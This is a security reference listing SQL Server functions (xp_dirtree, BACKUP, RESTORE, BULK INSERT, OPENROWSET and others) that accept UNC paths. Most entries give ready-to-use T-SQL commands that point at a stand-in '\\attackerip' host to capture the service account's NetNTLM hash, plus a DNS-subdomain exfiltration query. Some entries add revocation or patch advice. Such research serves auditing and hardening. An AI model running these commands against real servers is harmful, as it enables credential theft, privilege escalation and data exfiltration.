**Description of Issue**

This is a list of native SQL Server functions/commands that support UNC path [injections] by default. The primary concern is that least privilege SQL/Windows logins will have the ability to perform UNC path injection attacks against the native SQL Server functions to obtain the NetNTLM password hash for the SQL Server service account. The SQL Server service account has sysadmin privileges by default in all versions of SQL Server.  As result, UNC path injection can be used as a semi-reliable privilege escalation technique if the password hash can be cracked offline or relayed to another server. 

Also, UNC path injection can be used for out-of-band data exfiltration using DNS sub domains.  It can be used via direct access or SQL injection attacks.  Any of the techniques below could be leveraged to that end. For example, the injection below would perform a DNS query for "master.dataexfildomain.com".
<pre>
SELECT * FROM fn_trace_gettable('\\'+(SELECT name from master..sysdatabases where database_id=1)+'.dataexfildomain.com',default)
</pre>

**General Recommendations**

REVOKE default permissions from the public role that allows the execution of stored procedures/functions that can be used to perform UNC path injection.  Do not provide SQL/Windows logins with execute permission on stored procedures/functions that can be used to perform UNC path injection unless it is required for a defined business purpose. Also, ensure that the [MS16-136](https://technet.microsoft.com/library/security/MS16-136) patch has been applied to prevent exploitation of UNC path injection in the BACKUP and RESTORE functions.  Please note that no patch is available for SQL Server 2008 and prior.



Note: This list is most likely not complete.

-----------------------------------------------------------------------
## UNC Path Injections: Executable by the Public Fixed Server Role 

All of the stored procedures/functions listed in this section are supported by SQL Server 2000 to 2016 (excluding Azure).

**xp_dirtree**

Commands: 
* `xp_dirtree '\\attackerip\file'`

Notes: EXECUTE by default

Recommendation: `REVOKE EXECUTE ON xp_dirtree TO public`

**xp_fileexist**

Commands: 
* `xp_fileexist '\\attackerip\file'`

Notes: EXECUTE by default

Recommendation: `REVOKE EXECUTE ON xp_fileexist TO public`

**BACKUP**

Commands: 
* `BACKUP LOG [TESTING] TO DISK = '\\attackerip\file'`
* `BACKUP DATABASE [TESTING] TO DISK = '\\attackeri\file'`

Notes: The Public role can't actually execute the BACKUP, but the UNC path is resolved prior to the authorization check.

Recommendation: Apply MS16-136. No patch available for SQL Server 2008 and prior.

**RESTORE**

Commands:
* `RESTORE LOG [TESTING] FROM DISK = '\\attackerip\file'`
* `RESTORE DATABASE [TESTING] FROM DISK = '\\attackerip\file'`
* `RESTORE HEADERONLY FROM DISK = '\\attackerip\file'`
* `RESTORE FILELISTONLY FROM DISK = '\\attackerip\file'`
* `RESTORE LABELONLY FROM DISK = '\\attackerip\file'`
* `RESTORE REWINDONLY FROM DISK = '\\attackerip\file'`
* `RESTORE VERIFYONLY FROM DISK = '\\attackerip\file'`

Notes: The Public role can't actually execute the RESTORE, but the UNC path is resolved prior to the authorization check.

Recommendation: Apply MS16-136. No patch available for SQL Server 2008 and prior.

**sys.sp_add_log_shipping_primary_database**

Commands:
* `exec master.sys.sp_add_log_shipping_primary_database master,'c:\temp','\\server\path'`

Notes: The Public role can't actually setup the primary database for a log shipping configuration, but the UNC path is resolved prior to the authorization check. https://docs.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-add-log-shipping-primary-database-transact-sql

Recommendation: `REVOKE EXECUTE ON sys.sp_add_log_shipping_primary_database TO PUBLIC`

-----------------------------------------------------------------------
## UNC Path Injections: Executable by Sysadmin and Other Roles

Note: Almost every stored procedure/function listed below supports UNC file paths by design.

**CREATE ASSEMBLY**
<pre>
-- Create assembly
CREATE ASSEMBLY HelloWorld FROM '\\attackerip\file' WITH PERMISSION_SET = SAFE;
GO
</pre>

**sp_addextendedproc**
<pre>
-- Add exteneded stored procedure
sp_addextendedproc 'xp_hello','\\attackerip\file'
</pre>

**Create Certificate**
<pre>
-- Create Certificate
CREATE CERTIFICATE testing123  
    FROM EXECUTABLE FILE = '\\attackerip\file';
GO  
</pre>

**Backup Certificate**
<pre>
-- Backup Certificate
BACKUP CERTIFICATE test01 TO FILE = '\\attackerip\file'
	WITH PRIVATE KEY (decryption by password = 'superpassword',
	FILE = '\\attackerip\file',
	encryption by password = 'superpassword');
go
</pre>

**BACKUP MASTER KEY**
<pre>
-- Backup to file - Master Key
BACKUP MASTER KEY TO FILE = '\\attackerip\file'
	ENCRYPTION BY PASSWORD = 'password'
GO
</pre>

**BACKUP SERVICE MASTER KEY**
<pre>
-- Backup to file - Service Master Key
BACKUP SERVICE MASTER KEY TO FILE = '\\attackerip\file'
	ENCRYPTION BY PASSWORD = 'password'
go
</pre>

**RESTORE MASTER KEY**
<pre>
-- Restore from file - Master Key
RESTORE MASTER KEY FROM FILE = '\\attackerip\file'
	DECRYPTION BY PASSWORD = 'password'
	ENCRYPTION BY PASSWORD = 'password'
go
</pre>

**RESTORE SERVICE MASTER KEY**
<pre>
-- Restore from file - Service Master Key
RESTORE SERVICE MASTER KEY FROM FILE = '\\attackerip\file'
	DECRYPTION BY PASSWORD = 'password'
go
</pre>

**BULK INSERT - FROM**
<pre>
-- Read data from file - Bulk insert 1
CREATE TABLE #TEXTFILE (column1 NVARCHAR(100))
BULK INSERT #TEXTFILE FROM '\\attackerip\file' 
DROP TABLE #TEXTFILE
</pre>

**BULK INSERT - WITH**
<pre>
-- Read data from file - Bulk insert 2
CREATE TABLE #TEXTFILE (column1 NVARCHAR(100))
BULK INSERT #TEXTFILE FROM '\\attackerip\file' 
WITH (FORMATFILE = '\\testing21\file')
DROP TABLE #TEXTFILE
</pre>

**sys.fn_xe_file_target_read_file**
<pre>
-- Read data from a file - fn_xe_file_target_read_file
SELECT * FROM sys.fn_xe_file_target_read_file ('\\attackerip\file','\\attackerip\file',null,null)
GO
</pre>

**sys.fn_get_audit_file**
<pre>
-- Read data from a file - fn_get_audit_file
SELECT * FROM sys.fn_get_audit_file ('\\attackerip\file','\\attackerip\file',default,default);  
GO  
</pre>

**sys.fn_trace_gettable**
<br>Note: Requires ALTER TRACE permission on the server.
<pre>
-- Read trace file into temp table
SELECT * INTO temp_trc  
FROM fn_trace_gettable('\\attackerip\file.trc', default);  

-- Read trace file 
SELECT * FROM fn_trace_gettable('\\attackerip\file.trc', default);  
</pre>

**CREATE SERVER AUDIT**
<pre>
-- Create Server Audit to File
CREATE SERVER AUDIT TESTING TO FILE ( FILEPATH = '\\attackerip\file');
GO
</pre>

**CREATE CRYPTOGRAPHIC PROVIDER**
<pre>
-- Install a cryptographic provider  
sp_configure 'EKM provider enabled',1
RECONFIGURE
GO
CREATE CRYPTOGRAPHIC PROVIDER SecurityProvider FROM FILE = '\\attackerip\file';  
GO
</pre>

**CREATE EXTERNAL FILE FORMAT**
<pre>
-- External file format - Azure only
CREATE EXTERNAL FILE FORMAT myfileformat WITH (FORMATFILE = '\\testing21\file');
GO 
</pre>

**xp_subdirs**
<pre>
-- xp_subdirs
xp_subdirs '\\attackerip\file'
</pre>

**xp_cmdshell**
<pre>
-- xp_cmdshell 
xp_cmdshell 'dir \\attackerip\file'
</pre>

**fn_dump_dblog**
<pre>
-- requires sysadmin or db_owner role
SELECT  * FROM fn_dump_dblog(NULL,NULL,'DISK',1
,'\\attackerip\fakefile.bak'
,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL,   NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL,   NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL,   NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL,   NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL,   NULL,NULL,NULL,NULL,NULL,NULL
,NULL,NULL,NULL,NULL)
</pre>

**OpenRowSet: Shared Account Fun**

This should work on SQL Server 2005 and later.  This technique can also be used to transparently execute commands on remote SQL Servers if the servers share a service account and you are running as a sysadmin. This is just exploiting shared service accounts in another way.

<pre>
-- Enable advanced options
EXEC sp_configure 'show advanced options', 1
RECONFIGURE
GO

-- Enabled ad hoc queries
EXEC sp_configure 'ad hoc distributed queries', 1
RECONFIGURE
GO

-- Execute SQL query on a remote SQL Server as a sysadmin.  This uses the SQL Server service account to authenticate to the remote SQL Server instance. 
DECLARE @sql NVARCHAR(MAX)
set @sql = 'select a.* from openrowset(''SQLNCLI'', ''Server=SQLSERVER2;Trusted_Connection=yes;'', ''select * from master.dbo.sysdatabases'') as a'
select @sql
EXEC sp_executeSQL @sql
</pre>

**OpenRowSet: Microsoft.Jet.OLEDB.4.0**

Ref: https://www.experts-exchange.com/articles/3025/Retrieving-Data-From-Excel-Using-OPENROWSET.html

Ref: https://msdn.microsoft.com/en-us/library/ms179856.aspx
<pre> 
SELECT * FROM OPENDATASOURCE('Microsoft.Jet.OLEDB.4.0',
'Data Source=\\server1\DataFolder\Documents\TestExcel.xls;Extended Properties=EXCEL 5.0')...[Sheet1$] ; 
</pre>

<pre>
-- Excel 97-2003
-- Requires ad-hoc queries to be enabled and the provider to be installed.
SELECT * 
FROM OPENROWSET('Microsoft.Jet.OLEDB.4.0',
    'Excel 8.0;HDR=YES;Database=\\server\temp\Products.xls',
    'select * from [ProductList$]');
</pre>

**OpenRowSet: Microsoft.ACE.OLEDB.12.0**
<pre>
-- Excel 2007-2010 
-- Requires ad-hoc queries to be enabled and the provider to be installed.
SELECT * 
FROM OPENROWSET('Microsoft.ACE.OLEDB.12.0',
    'Excel 12.0 Xml;HDR=YES;Database=\\server\temp\Products.xlsx',
    'SELECT * FROM [ProductList$]');
</pre>

<pre>
--old Excel with new ACE driver - working query 1 (unc injection)
SELECT * --INTO #productlist
FROM OPENROWSET('Microsoft.ACE.OLEDB.12.0',
    'Excel 8.0;HDR=YES;Database=\\server\temp\Products.xls',
    'SELECT * FROM [ProductList$]');
</pre>

<pre>
--old Excel with new ACE driver - working query 2 (unc injection)
SELECT * --INTO #productlist
FROM OPENROWSET('Microsoft.ACE.OLEDB.12.0',
    'Excel 12.0;HDR=YES;Database=\\server\temp\Products.xls',
    'SELECT * FROM [ProductList$]');
</pre>

<pre>
SELECT * --INTO #productlist
FROM OPENROWSET('Microsoft.ACE.OLEDB.12.0',
    'Excel 12.0 Xml;HDR=YES;Database=\\server\temp\Products.xlsx',
    'SELECT * FROM [ProductList$]');
</pre>
        

**WebDAV Notes**

Below are some formats supported for WebDAV.
<pre>
xp_dirtree '\\hostname@SSL\test'      --ssl 443
xp_dirtree '\\hostname@SSL@1234\test' --ssl port 1234
xp_dirtree '\\hostname@1234\test'     --http
</pre>

## UNC Path Injections: 3rd Party Procedures Executable by the Public Fixed Server Role 
Below are SQL Server stored procedures that suffer from UNC path injection that are associated with non default software.


**Requires installation of SCCM Client Push (Common)**<br>
Reference:<br>
https://twitter.com/_Mayyhem/status/1540338845832679424 <br>
https://www.anoopcnair.com/sccm-client-push-installation-status-using-sql-query/

<pre>
USE [CM_PS1]
GO

DECLARE @return_value int

EXEC	@return_value = [dbo].[sp_CP_GenerateCCRByName]
 	@MachineNameList = N'Target System Name Here',
 	@SiteCode = N'PS1',
	@bForced = false,
 	@bForceReinstall = false

SELECT 'Return Value' = @return_value
</PRE>

